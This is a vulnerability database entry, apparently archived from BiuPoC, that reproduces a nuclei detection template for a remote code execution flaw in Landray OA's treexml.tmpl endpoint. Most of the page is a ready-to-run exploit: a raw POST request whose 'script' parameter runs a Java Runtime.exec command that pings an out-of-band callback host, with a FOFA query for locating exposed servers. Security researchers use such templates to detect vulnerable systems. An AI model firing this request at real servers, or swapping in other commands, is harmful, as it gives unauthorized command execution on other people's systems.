---
title: 'landray-oa-treexml-rce: Landray OA Treexml.tmpl - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/landray/landray-oa-treexml-rce.yaml
biupoc_url: https://poc.biu.life/ti/ZyAk8bJSeKVjoElTKUmpOioK66-WvD7UzQhO0LQl-kHYhtXYvCvyKAlWjAO-o-HhuBKtmBW1hj0ROLFlx0xd8w0GlrzMdkG1X73ANeo5rjTTH8zBU5c
references:
- https://github.com/tangxiaofeng7/Landray-OA-Treexml-Rce
- https://s4e.io/tools/landray-office-automation-treexmltmpl-remote-code-execution
- https://www.hackjie.com/docs/3285.html
- https://github.com/tangxiaofeng7/Landray-OA-Treexml-Rce/blob/main/landray-oa-treexml-rce.yaml
- https://qkl.seebug.org/vuldb/ssvid-99542
- https://github.com/projectdiscovery/nuclei-templates/issues/7994
---

# landray-oa-treexml-rce: Landray OA Treexml.tmpl - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZyAk8bJSeKVjoElTKUmpOioK66-WvD7UzQhO0LQl-kHYhtXYvCvyKAlWjAO-o-HhuBKtmBW1hj0ROLFlx0xd8w0GlrzMdkG1X73ANeo5rjTTH8zBU5c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a remote command execution vulnerability in Lanling OA treexml.tmpl. An attacker can obtain server permissions by sending a specific request package.

## PoC

```yaml
id: landray-oa-treexml-rce

info:
  name: Landray OA Treexml.tmpl - Remote Code Execution
  author: tangxiaofeng7,SleepingBag945
  severity: high
  description: |
    There is a remote command execution vulnerability in Lanling OA treexml.tmpl. An attacker can obtain server permissions by sending a specific request package.
  reference:
    - https://github.com/tangxiaofeng7/Landray-OA-Treexml-Rce/blob/main/landray-oa-treexml-rce.yaml
    - https://vuls.info/PeiQi/wiki/oa/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8COA%20treexml.tmpl%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/#_4
  classification:
    cpe: cpe:2.3:a:landray:landray_office_automation:*:*:*:*:*:*:*:*
    cwe-id: CWE-78,CWE-94
  metadata:
    verified: true
    max-request: 1
    vendor: landray
    product: landray_office_automation
    fofa-query: app="Landray-OA系统"
  tags: landray,oa,treexml,rce,vuln

http:
  - raw:
      - |
        POST /data/sys-common/treexml.tmpl HTTP/1.1
        Host: {{Hostname}}
        Pragma: no-cache
        Content-Type: application/x-www-form-urlencoded

        s_bean=ruleFormulaValidate&script=try {String cmd = "ping {{interactsh-url}}";Process child = Runtime.getRuntime().exec(cmd);} catch (IOException e) {System.err.println(e);}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body
        words:
          - "<RestResponse><success>"
          - "<confirm>"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022067767ae512fbcdc91b9d30afd5ab389813d30bff5b490c4b8c0fe3d59c39010702207c8e6a28d4d5b9382ede0f9babc9cec08001005d529c9e081d41e912db82441a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_landray-oa-treexml-rce-landray-oa-treexml-tmpl-remote-code-execution.yaml`](../../pocs/2025/2025_landray-oa-treexml-rce-landray-oa-treexml-tmpl-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/landray/landray-oa-treexml-rce.yaml
- https://github.com/tangxiaofeng7/Landray-OA-Treexml-Rce
- https://s4e.io/tools/landray-office-automation-treexmltmpl-remote-code-execution
- https://www.hackjie.com/docs/3285.html
- https://github.com/tangxiaofeng7/Landray-OA-Treexml-Rce/blob/main/landray-oa-treexml-rce.yaml
- https://qkl.seebug.org/vuldb/ssvid-99542
- https://github.com/projectdiscovery/nuclei-templates/issues/7994
